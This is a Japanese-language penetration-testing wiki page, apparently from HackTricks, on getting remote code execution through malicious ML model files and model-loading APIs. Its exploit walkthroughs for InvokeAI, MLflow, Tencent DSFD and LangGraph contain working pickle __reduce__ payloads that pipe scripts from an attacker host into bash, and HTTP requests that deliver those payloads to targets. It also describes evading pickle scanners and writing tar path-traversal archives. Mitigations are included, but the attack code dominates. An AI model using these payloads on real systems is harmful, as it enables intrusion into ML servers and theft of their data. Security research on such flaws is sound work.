# <span class="translation-source-anchor" id="models-rce"></span>RCEモデル

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>RCEへのモデルの読み込み

機械学習モデルは通常、ONNX、TensorFlow、PyTorchなど、さまざまな形式で共有されます。これらのモデルは、開発者のマシンや本番システムに読み込んで使用できます。通常、モデルに悪意のあるコードが含まれているべきではありませんが、意図された機能として、またはモデル読み込みライブラリの脆弱性により、モデルがシステム上で任意のコードを実行するために使われる場合があります。

このカテゴリに属する代表的な脆弱性を以下の表に示します。

| **フレームワーク／ツール**        | **脆弱性（該当する場合はCVE）**                                                    | **RCEの攻撃経路**                                                                                                                           | **参照資料**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch**（Python）        | *における安全でないデシリアライズ* `torch.load` **（CVE-2025-32434）**                                                              | モデルのチェックポイントに含まれる悪意のあるpickleによってコードが実行される（`weights_only`の保護機能を回避）                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**、**CVE-2022-1471**                                                                         | SSRFと悪意のあるモデルのダウンロードによってコードが実行される。管理APIにおけるJavaデシリアライズによるRCE。                                        | |
| **NVIDIA Merlin トランスフォーマー4Rec** | `torch.load`による安全でないチェックポイントのデシリアライズ **（CVE-2025-23298）**                                           | 信頼されていないチェックポイントが、`load_model_trainer_states_from_checkpoint`の実行中にpickleのreducerを起動し、MLワーカーでコードを実行する            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph**（SQLite／Redisチェックポインター） | SQLインジェクションと安全でないMessagePack拡張フック **（CVE-2025-67644、CVE-2026-28277、CVE-2026-27022）** | ユーザー制御の`filter`キーによってSQL／JSONパス構文が注入され、`UNION SELECT`で偽のチェックポイント行が作成される。その後、`msgpack`のデシリアライズによって攻撃者が指定したPythonコードがインポートされ、呼び出される | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678**（安全でないYAML）<br> **CVE-2024-3660**（Keras Lambda）                                                      | YAMLからモデルを読み込むと`yaml.unsafe_load`が使われる（コード実行）<br> **Lambda**レイヤーを含むモデルを読み込むと、任意のPythonコードが実行される          | |
| TensorFlow（TFLite）         | **CVE-2022-23559**（TFLiteの解析）                                                                                          | 細工された`.tflite`モデルが整数オーバーフローを引き起こし、ヒープを破損させる（RCEの可能性）                                                      | |
| **Scikit-learn**（Python）   | **CVE-2020-13092**（joblib/pickle）                                                                                           | `joblib.load`でモデルを読み込むと、攻撃者の`__reduce__`ペイロードを含むpickleが実行される                                                   | |
| **NumPy**（Python）          | **CVE-2019-6446**（安全でない`np.load`）*議論あり*                                                                              | `numpy.load`はデフォルトでpickle化されたオブジェクト配列を許可していたため、悪意ある`.npy/.npz`によってコードが実行される                                            | |
| **ONNX / ONNX ランタイム**     | **CVE-2022-25882**（ディレクトリトラバーサル）<br> **CVE-2024-5187**（tarトラバーサル）                                                    | ONNXモデルの外部重みファイルへのパスがディレクトリ外を指し、任意のファイルを読み取れる<br> 悪意あるONNXモデルのtarファイルは任意のファイルを上書きできる（RCEにつながる） | |
| ONNX Runtime（設計上のリスク）  | *（CVEなし）* ONNXのカスタム演算子／制御フロー                                                                                    | カスタム演算子を含むモデルでは、攻撃者のネイティブコードを読み込む必要がある。複雑なモデルグラフはロジックを悪用し、意図しない計算を実行させる可能性がある   | |
| **NVIDIA Tritonサーバー**    | **CVE-2023-31036**（パストラバーサル）                                                                                          | `--model-control`を有効にしてモデル読み込みAPIを使用すると、相対パスによるトラバーサルでファイルを書き込める（例：RCEを目的として`.bashrc`を上書きする）    | |
| **GGML（GGUF形式）**      | **CVE-2024-25664 … 25668**（複数のヒープオーバーフロー）                                                                         | 不正な形式のGGUFモデルファイルがパーサーでヒープバッファオーバーフローを引き起こし、被害者のシステム上で任意のコードを実行できる                     | |
| **Keras（旧形式）**   | *（新たなCVEなし）* レガシーKeras H5モデル                                                                                         | Lambdaレイヤーのコードを含む悪意あるHDF5（`.h5`）モデルは、読み込み時にコードを実行する（Kerasのsafe_modeは旧形式には適用されない—「ダウングレード攻撃」） | |
| **その他**（一般）        | *設計上の欠陥* – Pickleシリアライズ                                                                                         | 多くのMLツール（例：pickleベースのモデル形式、Pythonの`pickle.load`）は、対策が講じられていない限り、モデルファイルに埋め込まれた任意のコードを実行する | |
| **NeMo / uni2TS / FlexTok（Hydra）** | 信頼できないメタデータが`hydra.utils.instantiate()`に渡される **（CVE-2025-23304、CVE-2026-22584、FlexTok）** | 攻撃者が制御するモデルのメタデータ／設定で`_target_`に任意の呼び出し可能オブジェクト（例：`builtins.exec`）を指定でき、読み込み時に実行される。「安全な」形式（`.safetensors`、`.nemo`、リポジトリの`config.json`）でも同様 | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

さらに、[PyTorch](https://github.com/pytorch/pytorch/security)で使われているものなど、Pythonのpickleベースのモデルの中には、`weights_only=True`を指定せずに読み込むと、システム上で任意のコードを実行できるものがあります。そのため、pickleベースのモデルは、上の表に記載されていないものも含め、この種の攻撃に特に脆弱な可能性があります。

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>pickleベースのチェックポイントに対する静的検査の回避

制限なしの`pickle.load()`、`joblib.load()`、または`torch.load(..., weights_only=False)`を呼び出すモデル読み込み経路は、単なるパーサーではなく、コード実行につながる経路です。<sup>[[22]](#references)</sup> PyTorch 2.6では、カスタムのpickleモジュールが指定されていない場合、`torch.load()`の既定値は`weights_only=True`です。以下の例でサポート対象外のオブジェクトを読み込むには、制限のないローダー、またはこの保護を無効にするアプリケーションが必要です。<sup>[[4]](#references)</sup> 静的スキャンで問題が検出されなかったとしても、この境界が変わるわけではありません。<sup>[[21]](#references)</sup>

基本的な`__reduce__`プリミティブについては[Python pickleのデシリアライズ](../pentesting-web/deserialization/#pickle)を、実行時のインポートチェックについては[FicklingのMLインポート許可リスト](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling)を参照してください。

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>呼び出し可能オブジェクトを登録し、`EXT2`で解決する

pickleは`REDUCE`を介して`copyreg.add_extension`を呼び出し、攻撃者が選んだ数値の拡張コードにモジュール名と名前のペアを登録できます。後続の`EXT2`がそのコードを呼び出し可能オブジェクトに解決し、さらに別の`REDUCE`でそれを呼び出せます。したがって、重要な呼び出し可能オブジェクトは、`GLOBAL`または`STACK_GLOBAL`オペコードのオペランドではありません。Binarlyは`multiprocessing.util.spawnv_passfds`を使ってこれを実証しました。評価対象の5つのスキャナーのうち4つが見逃した一方、SaferPickleは検出しました。レジストリの変更と`EXT2`による解決は、同じアンピックリング処理の中で行われます。<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

これはオペコードの概略であり、完全なチェックポイントではありません。外側のローダーが、周囲のpickleストリームを受け入れる必要があります。`GLOBAL`オペランドだけを検索して危険な呼び出し可能オブジェクトを探すスキャナーでは、その後の検索を見逃します。また、`EXT2`に対応していないスキャナーは、判定を出す前に失敗する可能性があります。厳格な許可リストでも、`copyreg.add_extension`自体を拒否する可能性があります。<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>生成されたコードオブジェクト型を通常の関数の背後に隠す

別のpickleチェーンでは、`type(copy.copy)`から`FunctionType`を、`type(copy.copy.__code__)`から`CodeType`を取得し、渡されたバイトコードからコードオブジェクトを生成して、それを関数としてラップし、呼び出すことができます。公開された亜種では、`operator.methodcaller('__getattribute__', '__code__')`を介して`__code__`を取得するため、pickle内でどちらのコンストラクターも名前を指定してインポートする必要はありません。その`CodeType(...)`のフィールド構成とバイトコードはCPythonのバージョンに依存するため、別のインタープリター向けに作られたペイロードは、実行前に失敗する可能性があります。SaferPickleは実証サンプルを検出したものの、判定を`suspicious`に引き下げました。評価対象となった他の4つのスキャナーは見逃しました。<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>pickleの引数から2回目のモデル読み込みを呼び出す

外側のpickleは、攻撃者が用意したシリアライズ済みモデルを引数として`torch.storage._load_from_bytes`を呼び出せます。この関数は`torch.load(io.BytesIO(b), weights_only=False)`を呼び出すため、トップレベルのオペコードスキャナーには1つの呼び出し可能オブジェクトに渡されたバイト列として見える場合でも、ネストされたモデルはweights-onlyの制限なしでデシリアライズされます。ただし、外側のロードでその呼び出し可能オブジェクトが許可されている必要があります。`weights_only=True`を指定しても、外側のpickleで自動的に許可されるわけではありません。ネストされたバイト列を再帰的に調べないスキャナーは、内側の`GLOBAL`/`REDUCE`チェーンを見逃す可能性があります。<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>ロード時に古いpickleのモジュール名を解決する

pickleプロトコル3未満の場合、Pythonのデフォルト設定`fix_imports=True`では、`GLOBAL`参照の`commands.run`が`_compat_pickle.IMPORT_MAPPING`を通じて`subprocess.run`に対応付けられます。そのため、モジュール名の文字列そのものを`subprocess`の拒否リストと照合するスキャナーでは、実行時の呼び出し可能オブジェクトを見逃す可能性があります。この手法には、互換性マッピングを維持し、変換後の呼び出し引数を受け付けるローダーが必要です。<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>ZIP専用スキャナーを迂回する非ZIP形式のチェックポイント

形式の選択は、オペコードの検査とは別に失敗することがあります。Binarlyの調査によると、ModelScan 0.8.8は`.bin`、`.pt`、`.pth`、`.ckpt`ファイルをZIP専用のPyTorchスキャナーに振り分け、非ZIPのpickleストリームを通常のpickleスキャナーにフォールバックせずにスキップしていました。また、`torch.load()`が受け付ける一方で、ModelScanとJFrogが検査しなかった、レガシーなTAR形式のモデル構成についても報告しています。これらはスキャナーのバージョンに固有の欠陥であり、すべてのモデルスキャナーに当てはまるものではありません。<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>静的パーサーが不正な末尾に到達する前に実行する

`pickletools.genops()`でpickle全体を走査するスキャナーは、有効な`REDUCE`の後にある切り詰められたオペコードで例外を発生させることがあります。制限のないアンピックラーは、その末尾に到達する前にすでに呼び出し可能オブジェクトを実行しており、読み込み全体が後から例外を発生させても、その実行は済んでいます。報告されたサンプルでは、実行を伴う`REDUCE`の直後に切り詰められた`BINUNICODE`を置いていました。そのため`pickletools.genops()`は失敗しましたが、それ以前にファイル書き込みの副作用が発生していました。これは、パーサーエラーを問題なしとみなすか、ファイルをスキップするスキャナーに対してのみ回避策となります。モデルが正常に返されなくても副作用が意味を持つ場合にのみ有効です。ロードの完了を必要とするターゲットは、このアーティファクトを拒否する可能性があります。<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydraのメタデータ → RCE（safetensorsでも動作）

`hydra.utils.instantiate()`は、設定／メタデータオブジェクト内のドット区切りの任意の`_target_`をインポートして呼び出します。Hugging Face Transformersなどのライブラリが**信頼できないモデルメタデータ**を`instantiate()`に渡すと、攻撃者は、モデルのロード中に直ちに実行される呼び出し可能オブジェクトと引数を指定できます（pickleは不要）。<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

ペイロードの例（`.nemo`の`model_config.yaml`、リポジトリの`config.json`、または`.safetensors`内の`__metadata__`で動作）：

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

重要なポイント：
- NeMoの`restore_from/from_pretrained`、uni2TSのHugging Faceコーダー、FlexTokローダーで、モデルの初期化前に実行されます。
- Hydraの文字列ブロックリストは、代替のインポートパス（例：`enum.bltns.eval`）や、アプリケーションが解決する名前（例：`nemo.core.classes.common.os.system` → `posix`）によって回避できます。<sup>[[14]](#references)</sup>
- FlexTokは`ast.literal_eval`を使って文字列化されたメタデータも解析するため、Hydraの呼び出し前にDoS（CPU／メモリの枯渇）が可能です。

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 `torch.load`を介したInvokeAIのRCE（CVE-2024-12029）

`InvokeAI`は、Stable Diffusion向けの人気オープンソースWebインターフェースです。バージョン**5.3.1 – 5.4.2**では、任意のURLからモデルをダウンロードしてロードできるRESTエンドポイント`/api/v2/models/install`が公開されています。<sup>[[1]](#references)</sup>

内部では、このエンドポイントは最終的に次を呼び出します：

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

指定されたファイルが**PyTorchチェックポイント（`*.ckpt`）** の場合、`torch.load`は**pickleのデシリアライズ**を実行します。コンテンツはユーザーが制御するURLから直接取得されるため、攻撃者はチェックポイント内に独自の`__reduce__`メソッドを持つ悪意あるオブジェクトを埋め込めます。このメソッドは**デシリアライズ中**に実行され、InvokeAIサーバー上で**リモートコード実行（RCE）** につながります。

この脆弱性には**CVE-2024-12029**（CVSS 9.8、EPSS 61.17 %）が割り当てられました。

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>エクスプロイトの手順

1. 悪意あるチェックポイントを作成します：

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. `payload.ckpt`を、自分が管理するHTTPサーバー（例：`http://ATTACKER/payload.ckpt`）でホストします。
3. 脆弱なエンドポイントを呼び出します（認証不要）：

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAIがファイルをダウンロードすると、`torch.load()`を呼び出します。→ `os.system`ガジェットが実行され、攻撃者はInvokeAIプロセスの権限でコードを実行できます。

すぐに使えるエクスプロイト：**Metasploit**モジュール`exploit/linux/http/invokeai_rce_cve_2024_12029`が一連の処理を自動化します。<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>条件

•  InvokeAI 5.3.1～5.4.2（スキャンフラグのデフォルト値は**false**）
•  `/api/v2/models/install`に攻撃者がアクセス可能
•  プロセスにシェルコマンドを実行する権限がある

#### <span class="translation-source-anchor" id="mitigations"></span>緩和策

* **InvokeAI ≥ 5.4.3**にアップグレードしてください。パッチにより、デフォルトで`scan=True`が設定され、デシリアライズ前にマルウェアスキャンが実行されます。<sup>[[2]](#references)</sup>
* テンソルの状態辞書には、ドキュメントに記載されている `torch.load(file, weights_only=True)` API を使用してください。<sup>[[26]](#references)</sup> これによりアンピックル処理は制限されますが、サービス拒否は防止できません。<sup>[[4]](#references)</sup>
* モデルソースに対して許可リストや署名を適用し、最小権限でサービスを実行してください。

> ⚠️ **あらゆる** Pythonのpickleベース形式（多くの`.pt`、`.pkl`、`.ckpt`、`.pth`ファイルを含む）は、本質的に信頼できないソースからデシリアライズするのは危険であることを忘れないでください。

---

リバースプロキシの背後で古いバージョンの InvokeAI を使用している場合は、既存のモデルインストール用プロキシロケーションに次のルールを追加してください。Nginx は最初に一致したルールで処理を停止するため、CI の許可リストは `deny all` より前に置く必要があります。順序を逆にすると、CI クライアントもブロックされます。<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 NVIDIA Merlin Transformers4Rec：安全でない`torch.load`によるRCE（CVE-2025-23298）

NVIDIAのTransformers4Rec（Merlinの一部）には、安全でないチェックポイントローダーがあり、ユーザー指定のパスに対して`torch.load()`を直接呼び出していました。`torch.load`はPythonの`pickle`に依存するため、攻撃者が細工したチェックポイントは、デシリアライズ中にreducerを介して任意のコードを実行できます。<sup>[[5]](#references)</sup>

脆弱な処理経路（修正前）：`transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`。

RCEにつながる理由：Pythonのpickleでは、オブジェクトがreducer（`__reduce__`/`__setstate__`）を定義し、呼び出し可能オブジェクトと引数を返すことができます。アンピックル時にその呼び出し可能オブジェクトが実行されます。そのようなオブジェクトがチェックポイントに含まれている場合、重みが使われる前に実行されます。

最小限の悪意あるチェックポイントの例：

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

配布経路と被害範囲：
- リポジトリ、バケット、アーティファクトレジストリを通じて共有されるトロイの木馬化されたチェックポイント／モデル
- チェックポイントを自動的に読み込む、自動再開／デプロイのパイプライン
- 実行はトレーニング／推論ワーカー内で発生し、多くの場合、高い権限（例：コンテナ内のroot権限）で行われる

修正：コミット[b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)（PR #802）では、直接呼び出していた`torch.load()`を、`transformers4rec/utils/serialization.py`に実装された制限付きの許可リスト方式のデシリアライザーに置き換えました。新しいローダーは型とフィールドを検証し、読み込み中に任意の呼び出し可能オブジェクトが実行されるのを防ぎます。<sup>[[7]](#references)</sup>

PyTorchのチェックポイントに関する防御策：
- 信頼できないデータをアンピックルしないでください。可能な場合は[Safetensors](https://huggingface.co/docs/safetensors/index)やONNXなど、実行可能コードを含まない形式を優先してください。
- PyTorchのシリアライゼーションを使う必要がある場合は、`weights_only=True`（新しいバージョンのPyTorchでサポート）を指定するか、Transformers4Recのパッチに類似した、許可リスト方式のカスタムアンピックラーを使用してください。<sup>[[4]](#references)</sup>
- モデルの来歴と署名を確認し、デシリアライズをサンドボックス化してください（seccomp/AppArmor、非rootユーザー、ファイルシステムの制限、外部へのネットワーク接続の禁止）。
- チェックポイント読み込み時に、MLサービスから予期しない子プロセスが起動していないか監視し、`torch.load()`/`pickle`の使用状況を追跡してください。

PoCおよび脆弱性／パッチの参照先：<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- パッチ適用前の脆弱なローダー: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- 悪意のあるチェックポイントの概念実証: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- パッチ適用後のローダー: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>例 – 悪意のあるPyTorchモデルの作成

- モデルを作成する:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- モデルを読み込む:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Tencent FaceDetection-DSFD resnetのデシリアライズ（CVE-2025-13715 / ZDI-25-1183）

TencentのFaceDetection-DSFDは、ユーザーが制御できるデータをデシリアライズする`resnet`エンドポイントを公開しています。ZDIは、リモートの攻撃者が被害者に悪意のあるページ／ファイルを読み込ませ、それによって細工されたシリアライズ済みデータをこのエンドポイントに送信させ、`root`としてデシリアライズを実行させられることを確認しました。これにより、システムが完全に侵害されます。

このエクスプロイトの流れは、典型的なpickle悪用と同様です:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

デシリアライズ中に到達可能なあらゆるガジェット（コンストラクター、`__setstate__`、フレームワークのコールバックなど）を、転送手段がHTTP、WebSocket、監視対象ディレクトリに置かれたファイルのいずれであっても、同じ方法で悪用できます。



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraphのチェックポインターSQLi → MessagePack RCE

この攻撃チェーンが興味深いのは、攻撃者が**悪意のあるモデルファイルをアップロードする必要がない**点です。代わりに、アプリケーションが**AIエージェントの永続化API**（`get_state_history(..., filter=...)`）を公開しており、ユーザー入力がチェックポインターのクエリビルダーに到達します。

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. メタデータフィルターにおける構造的SQLi

脆弱なSQLiteのパターンは次のようなものでした:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

値は後でバインドされますが、`query_key`は**JSONパス文字列**に連結されるため、辞書キー内の`'`によって`'$.{query_key}'`から抜け出し、SQLを注入できます。同じ教訓は**JSONパス、識別子、演算子、`LIMIT`、TTLフィールド**にも当てはまります。プレースホルダーが保護するのは値だけであり、クエリ構文の構造ではありません。

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT`はデータ窃取にとどまらず、後続の処理先も狙える

このクエリは`type`とシリアライズされた`checkpoint`のバイト列を返し、それらは後で次のように処理されます:

```python
self.serde.loads_typed((type, checkpoint))
```

つまり、`WHERE`句のSQLiによって**偽の結果行**を注入できます:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

後続のコードが選択された列を解析、デシリアライズ、書き込み、または実行する場合、それらの列を各処理先に対応付けてください。このケースでは、偽の行によってSQLiが**攻撃者が制御するデシリアライズ**に変わります。

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. 安全でないMessagePack拡張フックは、コードガジェットと同等

LangGraphの`msgpack`処理では、入れ子のタプルを展開して次を実行するカスタム拡張フックが使われていました:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

したがって、`("os", "system", "id > /tmp/pwned")`と同等の内容をエンコードしたMessagePack拡張オブジェクトは`os`をインポートし、`system`を解決して、コマンドを実行します。AIフレームワークを調査する際は、動的インポート、リフレクション、または任意の呼び出し可能オブジェクトのディスパッチを行う**カスタムのMessagePack／JSON／pickleリバイバー**を確認してください。

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. エージェントフレームワークの実践的な監査パターン

次に到達するユーザー制御入力を確認します：
- 状態履歴／メモリ／再生／チェックポイント一覧表示API
- SQLやRedisクエリ断片を生成する構造化フィルタービルダー
- カスタムデシリアライザー（`pickle`、`msgpack`、`json`のオブジェクトフック、YAMLコンストラクター）
- 永続化レイヤーから返された行を信頼する復旧経路

この特定の連鎖は、信頼できないユーザーが`filter`を制御できる場合に、**SQLite**または**Redis**のチェックポインターを使用するセルフホスト型LangGraph環境に影響しました。脆弱性の開示で示された修正済みバージョンは、`langgraph-checkpoint-sqlite 3.0.1+`、`langgraph 1.0.10+`、`langgraph-checkpoint-redis 1.0.2+`、および`langgraph-checkpoint 4.0.1+`です。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFuncのアーティファクト上書きによるpickle RCE

`PythonModel`から作成したMLflow PyFuncは、シリアライズされたオブジェクトを`python_model.pkl`として保存できます。モデルのメタデータでは`mlflow.pyfunc.model`がローダーとして指定されており、MLflowの実装では保存したPythonモデルにこのファイル名が使用されます。その結果、アーティファクトストアへの書き込み権限が、後にモデルを読み込む別のアプリケーションでのコード実行につながる可能性があります。<sup>[[17]](#references)[[18]](#references)</sup>

有効な攻撃の連鎖は、**アーティファクトへの書き込み権限 → pickleの置き換え → 推論コンシューマーに再読み込みさせる**ことです。プロキシ経由の`mlflow-artifacts:/...`ルートを使う実験では、実験、実行、およびモデルのアーティファクトパスを列挙します。トラッキングサーバーは`/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`に対する`GET`および`PUT`を公開しています。<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

最小限のreducerでも、コンシューマーがアーティファクトをアンピックル化するとすぐにコマンドを実行できます。互換性の問題を避けるには、`MLmodel`で宣言されたPythonバージョンを使ってペイロードを生成します。<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

予測、スコアリング、デプロイなど、**既存のモデルを読み込む**操作を実行します。先に再学習しないでください。学習によって悪意のあるアーティファクトが新しいモデルに置き換えられる場合があります。アプリケーションエラーが発生しても、悪用が成立していないとは限りません。reducerは使用可能なモデルではなく、コマンドの整数終了ステータスを返します。まずはICMPやHTTPコールバックなど、観測可能な副作用で確認し、その後に最終ペイロードへ置き換えます。<sup>[[20]](#references)</sup>

評価時には、実行の作成権限と、別の実行に属するアーティファクトの上書き権限を区別します。認証と実行ごとの更新権限を確認し、`python_model.pkl`への予期しない変更を調査してください。また、モデルの来歴と完全性を実行境界の一部として扱います。現行のMLflowコードでは`MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false`の設定もサポートされており、cloudpickleデータを読み込む代わりに、コードから作成するモデルアーティファクトを推奨しています。<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>公開状態のモデルサーバーとMLインフラストラクチャ

悪意のあるモデルの読み込みだけが、MLインフラストラクチャ上でコードを実行する方法ではありません。ジョブ送信API、コード検証エンドポイント、セルフホスト型AIサービスによるモデルレジストリからのプルも、モデルファイルなしでコード実行につながる可能性があります。[公開状態のセルフホスト型AIサービス](AI-Exposed-Self-Hosted-AI-Services.md)を参照してください。

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>モデルからパストラバーサルへ

[**こちらのブログ記事**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)で解説したように、さまざまなAIフレームワークで使用されるモデル形式の多くは、通常`.zip`などのアーカイブをベースにしています。そのため、これらの形式を悪用してパストラバーサル攻撃を実行し、モデルが読み込まれるシステム上の任意のファイルを読み取れる可能性があります。<sup>[[16]](#references)</sup>

たとえば、次のコードを使うと、読み込み時に`/tmp`ディレクトリ内にファイルを作成するモデルを作れます。

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

または、次のコードを使うと、読み込み時に`/tmp`ディレクトリへのシンボリックリンクを作成するモデルを作れます。

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>詳説：Keras .kerasのデシリアライズとガジェット探索

.kerasの内部構造、LambdaレイヤーによるRCE、≤ 3.8における任意インポートの問題、修正後の許可リスト内でのガジェット探索について詳しく知りたい場合は、以下をご覧ください。


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [OffSecブログ – 「CVE-2024-12029 – InvokeAIにおける信頼できないデータのデシリアライズ」](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAIの修正コミット 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
